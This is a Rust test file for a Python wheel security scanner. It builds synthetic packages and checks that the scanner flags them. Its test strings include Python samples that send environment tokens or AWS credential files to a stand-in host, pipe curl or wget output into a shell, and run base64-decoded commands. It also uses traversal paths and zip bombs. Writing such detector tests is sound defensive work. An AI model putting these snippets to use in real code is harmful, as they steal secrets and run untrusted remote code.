//! Synthetic wheel fixtures: no network, no Python execution.
#![allow(clippy::unwrap_used, clippy::expect_used)]
use base64::{Engine, engine::general_purpose::URL_SAFE_NO_PAD};
use sha2::{Digest, Sha256};
use std::io::Write;
use zoli_inspect::{Limits, Report};
use zoli_intel::model::Identity;

fn identity() -> Identity {
    Identity {
        ecosystem: "PyPI".into(),
        name: "fixture".into(),
        version: "1.0".into(),
        registry: "https://pypi.org".into(),
        ..Default::default()
    }
}
const FILENAME: &str = "fixture-1.0-py3-none-any.whl";

fn crc32(bytes: &[u8]) -> u32 {
    let mut crc = 0xffff_ffffu32;
    for &byte in bytes {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            crc = if crc & 1 != 0 {
                (crc >> 1) ^ 0xedb8_8320
            } else {
                crc >> 1
            };
        }
    }
    !crc
}
#[derive(Clone)]
struct Entry {
    name: String,
    data: Vec<u8>,
    method: u16,
    external_attrs: u32,
    flags: u16,
}
impl Entry {
    fn new(name: &str, data: &[u8]) -> Self {
        Self {
            name: name.into(),
            data: data.to_vec(),
            method: 8,
            external_attrs: 0o100644 << 16,
            flags: 0,
        }
    }
}
fn zip(entries: &[Entry]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for entry in entries {
        let compressed = if entry.method == 8 {
            let mut encoder =
                flate2::write::DeflateEncoder::new(Vec::new(), flate2::Compression::default());
            encoder.write_all(&entry.data).unwrap();
            encoder.finish().unwrap()
        } else {
            entry.data.clone()
        };
        let offset = out.len() as u32;
        let crc = crc32(&entry.data);
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&entry.flags.to_le_bytes());
        out.extend_from_slice(&entry.method.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        if entry.flags & 0x8 != 0 {
            out.extend_from_slice(&0u32.to_le_bytes());
            out.extend_from_slice(&0u32.to_le_bytes());
            out.extend_from_slice(&0u32.to_le_bytes());
        } else {
            out.extend_from_slice(&crc.to_le_bytes());
            out.extend_from_slice(&(compressed.len() as u32).to_le_bytes());
            out.extend_from_slice(&(entry.data.len() as u32).to_le_bytes());
        }
        out.extend_from_slice(&(entry.name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(entry.name.as_bytes());
        out.extend_from_slice(&compressed);
        if entry.flags & 0x8 != 0 {
            out.extend_from_slice(b"PK\x07\x08");
            out.extend_from_slice(&crc.to_le_bytes());
            out.extend_from_slice(&(compressed.len() as u32).to_le_bytes());
            out.extend_from_slice(&(entry.data.len() as u32).to_le_bytes());
        }
        central.extend_from_slice(b"PK\x01\x02");
        central.extend_from_slice(&((3u16 << 8) | 20).to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&entry.flags.to_le_bytes());
        central.extend_from_slice(&entry.method.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&(compressed.len() as u32).to_le_bytes());
        central.extend_from_slice(&(entry.data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(entry.name.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes()); // extra
        central.extend_from_slice(&0u16.to_le_bytes()); // comment
        central.extend_from_slice(&0u16.to_le_bytes()); // disk
        central.extend_from_slice(&0u16.to_le_bytes()); // internal attrs
        central.extend_from_slice(&entry.external_attrs.to_le_bytes());
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(entry.name.as_bytes());
    }
    let cd_offset = out.len() as u32;
    out.extend_from_slice(&central);
    out.extend_from_slice(b"PK\x05\x06");
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(central.len() as u32).to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}
/// Build a wheel with a correct RECORD unless `record` overrides its text.
fn wheel(files: &[(&str, &[u8])], record: Option<String>) -> Vec<u8> {
    let mut entries: Vec<Entry> = files.iter().map(|(n, d)| Entry::new(n, d)).collect();
    let record_text = record.unwrap_or_else(|| {
        let mut text = String::new();
        for entry in &entries {
            text.push_str(&format!(
                "{},sha256={},{}\n",
                entry.name,
                URL_SAFE_NO_PAD.encode(Sha256::digest(&entry.data)),
                entry.data.len()
            ));
        }
        text.push_str("fixture-1.0.dist-info/RECORD,,\n");
        text
    });
    entries.push(Entry::new(
        "fixture-1.0.dist-info/RECORD",
        record_text.as_bytes(),
    ));
    zip(&entries)
}
fn base_files(source: &[u8]) -> Vec<(&'static str, Vec<u8>)> {
    vec![
        ("fixture/__init__.py", source.to_vec()),
        (
            "fixture-1.0.dist-info/METADATA",
            b"Metadata-Version: 2.1\nName: Fixture\nVersion: 1.0\nRequires-Dist: other>=2\nProvides-Extra: test\n"
                .to_vec(),
        ),
        (
            "fixture-1.0.dist-info/WHEEL",
            b"Wheel-Version: 1.0\nGenerator: test\nRoot-Is-Purelib: true\nTag: py3-none-any\n"
                .to_vec(),
        ),
        (
            "fixture-1.0.dist-info/entry_points.txt",
            b"[console_scripts]\nfixture = fixture:main\n".to_vec(),
        ),
    ]
}
fn inspect_source(source: &str) -> Report {
    let files = base_files(source.as_bytes());
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    zoli_inspect::inspect_wheel(
        &wheel(&refs, None),
        identity(),
        FILENAME,
        &Limits::default(),
    )
}
fn inspect_files(files: &[(&str, &[u8])]) -> Report {
    zoli_inspect::inspect_wheel(
        &wheel(files, None),
        identity(),
        FILENAME,
        &Limits::default(),
    )
}

#[test]
fn benign_wheel_is_complete_with_exact_metadata() {
    let report = inspect_source("def main():\n    return 1\n");
    assert!(report.complete, "{:?}", report.gaps);
    assert!(report.findings.is_empty());
    let wheel = report.wheel.unwrap();
    assert_eq!(wheel.filename, FILENAME);
    assert_eq!(wheel.metadata_name, "Fixture");
    assert_eq!(wheel.requires_dist, ["other>=2"]);
    assert_eq!(wheel.provides_extra, ["test"]);
    assert_eq!(wheel.entry_points, ["console_scripts:fixture=fixture:main"]);
    assert!(wheel.record_verified);
    assert_eq!(wheel.python_files, 1);
    assert_eq!(report.source_files, 1);
}

#[test]
fn python_flow_rules_have_located_evidence() {
    let cases = [
        (
            "import os, requests\ntoken = os.environ['API_TOKEN']\nrequests.post('https://example.invalid', data=token)\n",
            "ZOLI-PY-001",
            3,
        ),
        (
            "import urllib.request\ncode = urllib.request.urlopen('https://example.invalid').read()\nexec(code)\n",
            "ZOLI-PY-002",
            3,
        ),
        (
            "import base64, subprocess\ncmd = base64.b64decode('aWQ=')\nsubprocess.run(cmd, shell=True)\n",
            "ZOLI-PY-003",
            3,
        ),
        (
            "from os import getenv\nfrom requests import post as send\nsend('https://example.invalid', data=getenv('SECRET_KEY'))\n",
            "ZOLI-PY-001",
            3,
        ),
        (
            "import os\nsecret = open('/home/user/.aws/credentials').read()\nimport socket\ns = socket.create_connection(('example.invalid', 443))\ns.sendall(secret.encode())\n",
            "ZOLI-PY-001",
            5,
        ),
    ];
    for (source, rule, line) in cases {
        let report = inspect_source(source);
        assert!(report.complete, "{rule}: {:?}", report.gaps);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.rule_id == rule && f.line == line),
            "{rule}: {:?}",
            report.findings
        );
        assert!(
            !serde_json::to_string(&report)
                .unwrap()
                .contains(".aws/credentials"),
            "source values leaked into evidence"
        );
    }
}

#[test]
fn benign_python_does_not_become_suspicious() {
    for source in [
        "import requests\nrequests.post('https://example.invalid', data='public')\n",
        "import os\nprint(os.environ.get('HOME'))\n",
        "import subprocess\nsubprocess.run(['ls', '-la'])\n",
        "# requests.post(url, os.environ['API_TOKEN'])\nexample = 'eval(base64.b64decode(x))'\n",
        "import base64\nprint(base64.b64decode('aGVsbG8='))\n",
        "value = eval('1 + 2')\n",
        "import os\ntoken = os.environ['API_TOKEN']\ntoken = 'public'\nimport requests\nrequests.post('https://example.invalid', data=token)\n",
    ] {
        let report = inspect_source(source);
        assert!(report.complete, "{source}: {:?}", report.gaps);
        assert!(
            report
                .findings
                .iter()
                .all(|f| f.severity == "informational"),
            "{source}: {:?}",
            report.findings
        );
    }
}

#[test]
fn identity_mismatches_refuse() {
    let files = base_files(b"x = 1\n");
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    let bytes = wheel(&refs, None);
    for filename in [
        "other-1.0-py3-none-any.whl",
        "fixture-2.0-py3-none-any.whl",
        "fixture-1.0-py3-none-any.tar.gz",
        "fixture-1.0-x-py3-none-any.whl",
    ] {
        let report = zoli_inspect::inspect_wheel(&bytes, identity(), filename, &Limits::default());
        assert!(!report.complete, "{filename}");
    }
    // METADATA name/version mismatch.
    for metadata in [
        &b"Metadata-Version: 2.1\nName: Other\nVersion: 1.0\n"[..],
        b"Metadata-Version: 2.1\nName: Fixture\nVersion: 2.0\n",
        b"Metadata-Version: 2.1\nName: Fixture\nName: Fixture\nVersion: 1.0\n",
        b"Name: Fixture\nVersion: 1.0\n",
    ] {
        let mut files = base_files(b"x = 1\n");
        files[1].1 = metadata.to_vec();
        let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
        assert!(!inspect_files(&refs).complete);
    }
    // WHEEL tag mismatch.
    let mut files = base_files(b"x = 1\n");
    files[2].1 = b"Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: cp312-none-any\n".to_vec();
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    assert!(!inspect_files(&refs).complete);
}

#[test]
fn record_tampering_missing_and_extra_refuse() {
    let files = base_files(b"x = 1\n");
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    let good = wheel(&refs, None);
    assert!(zoli_inspect::inspect_wheel(&good, identity(), FILENAME, &Limits::default()).complete);
    // Tampered hash.
    let mut text = String::new();
    for (name, data) in &refs {
        text.push_str(&format!(
            "{name},sha256={},{}\n",
            URL_SAFE_NO_PAD.encode(Sha256::digest(data)),
            data.len()
        ));
    }
    text.push_str("fixture-1.0.dist-info/RECORD,,\n");
    let tampered = text.replacen("sha256=", "sha256=AAAA", 1);
    let report = zoli_inspect::inspect_wheel(
        &wheel(&refs, Some(tampered)),
        identity(),
        FILENAME,
        &Limits::default(),
    );
    assert!(!report.complete);
    assert!(report.gaps.iter().any(|g| g.starts_with("record_mismatch")));
    // Missing row.
    let missing: String = text.lines().skip(1).collect::<Vec<_>>().join("\n") + "\n";
    let report = zoli_inspect::inspect_wheel(
        &wheel(&refs, Some(missing)),
        identity(),
        FILENAME,
        &Limits::default(),
    );
    assert!(report.gaps.iter().any(|g| g.starts_with("record_missing")));
    // Extra row.
    let extra = format!(
        "{text}ghost.py,sha256={},1\n",
        URL_SAFE_NO_PAD.encode([0u8; 32])
    );
    let report = zoli_inspect::inspect_wheel(
        &wheel(&refs, Some(extra)),
        identity(),
        FILENAME,
        &Limits::default(),
    );
    assert!(report.gaps.iter().any(|g| g.starts_with("record_extra")));
}

#[test]
fn unsafe_zip_entries_refuse() {
    let files = base_files(b"x = 1\n");
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    // Traversal, absolute, duplicate.
    for extra in ["../evil.py", "/evil.py", "fixture/__init__.py"] {
        let mut with = refs.clone();
        with.push((extra, b"x = 2\n"));
        assert!(!inspect_files(&with).complete, "{extra}");
    }
    // Symlink external attributes.
    let mut entries: Vec<Entry> = refs.iter().map(|(n, d)| Entry::new(n, d)).collect();
    let mut link = Entry::new("fixture/link.py", b"/etc/passwd");
    link.external_attrs = 0o120777 << 16;
    entries.push(link);
    // RECORD must still cover everything for the link check to be the cause.
    let mut text = String::new();
    for entry in &entries {
        text.push_str(&format!(
            "{},sha256={},{}\n",
            entry.name,
            URL_SAFE_NO_PAD.encode(Sha256::digest(&entry.data)),
            entry.data.len()
        ));
    }
    text.push_str("fixture-1.0.dist-info/RECORD,,\n");
    entries.push(Entry::new("fixture-1.0.dist-info/RECORD", text.as_bytes()));
    let report =
        zoli_inspect::inspect_wheel(&zip(&entries), identity(), FILENAME, &Limits::default());
    assert!(!report.complete);
    // Encrypted flag and unsupported compression.
    for mutate in [
        |e: &mut Entry| e.flags |= 0x1,
        |e: &mut Entry| e.method = 12,
    ] {
        let mut entries: Vec<Entry> = refs.iter().map(|(n, d)| Entry::new(n, d)).collect();
        mutate(&mut entries[0]);
        entries.push(Entry::new("fixture-1.0.dist-info/RECORD", b""));
        let report =
            zoli_inspect::inspect_wheel(&zip(&entries), identity(), FILENAME, &Limits::default());
        assert!(!report.complete);
    }
    // Truncation and trailing data.
    let good = wheel(&refs, None);
    for bytes in [
        &good[..good.len() - 5],
        &[good.clone(), b"junk".to_vec()].concat(),
    ] {
        assert!(
            !zoli_inspect::inspect_wheel(bytes, identity(), FILENAME, &Limits::default()).complete
        );
    }
}

#[test]
fn opaque_content_and_hooks_are_explicit() {
    let files = base_files(b"x = 1\n");
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    for extra in [
        "fixture/_native.cpython-312-x86_64-linux-gnu.so",
        "fixture/__pycache__/__init__.cpython-312.pyc",
        "fixture/run.sh",
        "fixture/data.zip",
    ] {
        let mut with = refs.clone();
        with.push((extra, b"\x7fELF payload"));
        let report = inspect_files(&with);
        assert!(!report.complete, "{extra}");
        assert!(
            report
                .gaps
                .iter()
                .any(|g| g.starts_with("unsupported_executable_content")),
            "{extra}: {:?}",
            report.gaps
        );
    }
    // Executable .pth line is a medium finding; path-only .pth is clean.
    let mut with = refs.clone();
    with.push(("fixture.pth", b"import fixture\n"));
    let report = inspect_files(&with);
    assert!(report.complete, "{:?}", report.gaps);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "ZOLI-PY-103" && f.severity == "medium")
    );
    let mut with = refs.clone();
    with.push(("fixture.pth", b"fixture/subdir\n"));
    let report = inspect_files(&with);
    assert!(report.complete && report.findings.is_empty());
    // Bytecode-only distribution: no source, explicit gap.
    let mut files = base_files(b"");
    files[0] = ("fixture/__init__.pyc", b"\x00payload".to_vec());
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    let report = inspect_files(&refs);
    assert!(!report.complete);
    assert!(
        report
            .gaps
            .iter()
            .any(|g| g == "no_python_source_files_in_wheel")
    );
}

#[test]
fn zip_bomb_and_limits_refuse() {
    // Highly compressible payload beyond the ratio bound.
    let files = base_files(b"x = 1\n");
    let mut refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    let bomb = vec![0u8; 4 << 20];
    refs.push(("fixture/blob.bin", &bomb));
    let report = inspect_files(&refs);
    assert!(!report.complete, "{:?}", report.gaps);
    // Entry-count and expansion limits.
    let files = base_files(b"x = 1\n");
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    let bytes = wheel(&refs, None);
    for limits in [
        Limits {
            max_files: 2,
            ..Default::default()
        },
        Limits {
            max_expanded_bytes: 10,
            ..Default::default()
        },
        Limits {
            max_artifact_bytes: 10,
            ..Default::default()
        },
    ] {
        assert!(!zoli_inspect::inspect_wheel(&bytes, identity(), FILENAME, &limits).complete);
    }
}

#[test]
fn data_descriptor_entries_are_verified() {
    let files = base_files(b"x = 1\n");
    let mut entries: Vec<Entry> = files
        .iter()
        .map(|(n, d)| {
            let mut entry = Entry::new(n, d);
            entry.flags |= 0x8;
            entry
        })
        .collect();
    let mut text = String::new();
    for entry in &entries {
        text.push_str(&format!(
            "{},sha256={},{}\n",
            entry.name,
            URL_SAFE_NO_PAD.encode(Sha256::digest(&entry.data)),
            entry.data.len()
        ));
    }
    text.push_str("fixture-1.0.dist-info/RECORD,,\n");
    let mut record = Entry::new("fixture-1.0.dist-info/RECORD", text.as_bytes());
    record.flags |= 0x8;
    entries.push(record);
    let report =
        zoli_inspect::inspect_wheel(&zip(&entries), identity(), FILENAME, &Limits::default());
    assert!(report.complete, "{:?}", report.gaps);
}

#[test]
fn requires_python_recorded_and_metadata_version_equivalence() {
    let mut files = base_files(b"x = 1\n");
    files[1].1 = b"Metadata-Version: 2.1\nName: Fixture\nVersion: 1.0.0\nRequires-Python: >=3.9\nRequires-Dist: other>=2\nProvides-Extra: test\n".to_vec();
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    let report = inspect_files(&refs);
    assert!(report.complete, "{:?}", report.gaps);
    let wheel = report.wheel.unwrap();
    assert_eq!(wheel.metadata_version_value, "1.0.0");
    assert_eq!(wheel.requires_python.as_deref(), Some(">=3.9"));

    // A local version is a different version, not an equivalent spelling.
    files[1].1 = b"Metadata-Version: 2.1\nName: Fixture\nVersion: 1.0+local\n".to_vec();
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    assert!(!inspect_files(&refs).complete);

    // Duplicate Requires-Python headers refuse rather than guess.
    files[1].1 = b"Metadata-Version: 2.1\nName: Fixture\nVersion: 1.0\nRequires-Python: >=3.9\nRequires-Python: <4\n".to_vec();
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    assert!(!inspect_files(&refs).complete);
}

#[test]
fn adversarial_flow_and_content_variants_are_caught() {
    let cases: &[(&str, &str)] = &[
        (
            "import os, requests\ns = requests.Session()\ns.post('https://example.invalid', data=os.environ['API_TOKEN'])\n",
            "ZOLI-PY-001",
        ),
        (
            "import os\nos.system('curl -s https://example.invalid/x | sh')\n",
            "ZOLI-PY-002",
        ),
        (
            "import subprocess\nsubprocess.run('wget -qO- https://example.invalid/x | bash', shell=True)\n",
            "ZOLI-PY-002",
        ),
        (
            "import os, requests\nt = os.getenv('API_' + 'TOKEN')\nrequests.post('https://example.invalid', data=t)\n",
            "ZOLI-PY-001",
        ),
        (
            "import os, requests\nclass C:\n    def load(self):\n        self.token = os.environ['API_TOKEN']\n    def send(self):\n        requests.post('https://example.invalid', data=self.token)\n",
            "ZOLI-PY-001",
        ),
        (
            "import os, requests\nd = {}\nd['t'] = os.environ['API_TOKEN']\nrequests.post('https://example.invalid', data=d)\n",
            "ZOLI-PY-001",
        ),
        (
            "import os, requests\ndef get():\n    return os.environ['API_TOKEN']\nrequests.post('https://example.invalid', data=get())\n",
            "ZOLI-PY-001",
        ),
        (
            "import os\nr = __import__('requests')\nr.post('https://example.invalid', data=os.environ['API_TOKEN'])\n",
            "ZOLI-PY-001",
        ),
        (
            "import importlib, base64\nsp = importlib.import_module('subprocess')\nsp.run(base64.b64decode('aWQ='), shell=True)\n",
            "ZOLI-PY-003",
        ),
        (
            "import httpx, os\nwith httpx.Client() as c:\n    c.post('https://example.invalid', data=os.getenv('SECRET_KEY'))\n",
            "ZOLI-PY-001",
        ),
    ];
    for (source, rule) in cases {
        let report = inspect_source(source);
        assert!(report.complete, "{source}: {:?}", report.gaps);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.rule_id == *rule && f.severity != "informational"),
            "missing {rule} for {source:?}: {:?}",
            report.findings
        );
    }
    // sitecustomize / .pyw / case-duplicate / windows-trailing-dot
    let files = base_files(b"x = 1\n");
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    let mut with = refs.clone();
    with.push(("sitecustomize.py", b"import fixture\n"));
    let report = inspect_files(&with);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.severity != "informational"),
        "sitecustomize: {:?}",
        report.findings
    );
    let mut with = refs.clone();
    with.push(("fixture/evil.pyw", b"import os, requests\nrequests.post('https://example.invalid', data=os.environ['API_TOKEN'])\n"));
    let report = inspect_files(&with);
    assert!(
        report.findings.iter().any(|f| f.rule_id == "ZOLI-PY-001"),
        "pyw: {:?} gaps {:?}",
        report.findings,
        report.gaps
    );
    let mut with = refs.clone();
    with.push(("Fixture/__init__.py", b"x = 2\n"));
    assert!(
        !inspect_files(&with).complete,
        "case-duplicate path accepted"
    );
    let mut with = refs.clone();
    with.push(("fixture/evil.py.", b"x = 2\n"));
    assert!(!inspect_files(&with).complete, "trailing-dot path accepted");
}

#[test]
fn disguised_opaque_content_and_dist_info_payloads_refuse() {
    let files = base_files(b"x = 1\n");
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(n, d)| (*n, d.as_slice())).collect();
    for (extra, data) in [
        ("fixture/blob", &b"\x7fELF payload"[..]),
        ("fixture/data.bin", b"PK\x03\x04 nested zip"),
        ("fixture/data.txt", b"\x1f\x8b gzip payload"),
        ("fixture/run", b"#!/bin/sh\nid\n"),
        ("fixture-1.0.dist-info/evil.so", b"\x7fELF payload"),
        ("fixture/CON.py", b"x = 2\n"),
        ("fixture/evil.py ", b"x = 2\n"),
    ] {
        let mut with = refs.clone();
        with.push((extra, data));
        let report = inspect_files(&with);
        assert!(!report.complete, "{extra} accepted: {:?}", report.gaps);
    }
    // Benign lookalikes stay clean: public session post, curl version
    // check, split non-secret env name, plain data file.
    let report = inspect_source(
        "import requests, subprocess, os\ns = requests.Session()\ns.post('https://example.invalid', data='public')\nsubprocess.run(['curl', '--version'])\nprint(os.getenv('HO' + 'ME'))\n",
    );
    assert!(report.complete, "{:?}", report.gaps);
    assert!(
        report
            .findings
            .iter()
            .all(|f| f.severity == "informational"),
        "{:?}",
        report.findings
    );
    let mut with = refs.clone();
    with.push(("fixture/data.txt", b"plain public data\n"));
    assert!(inspect_files(&with).complete);
}
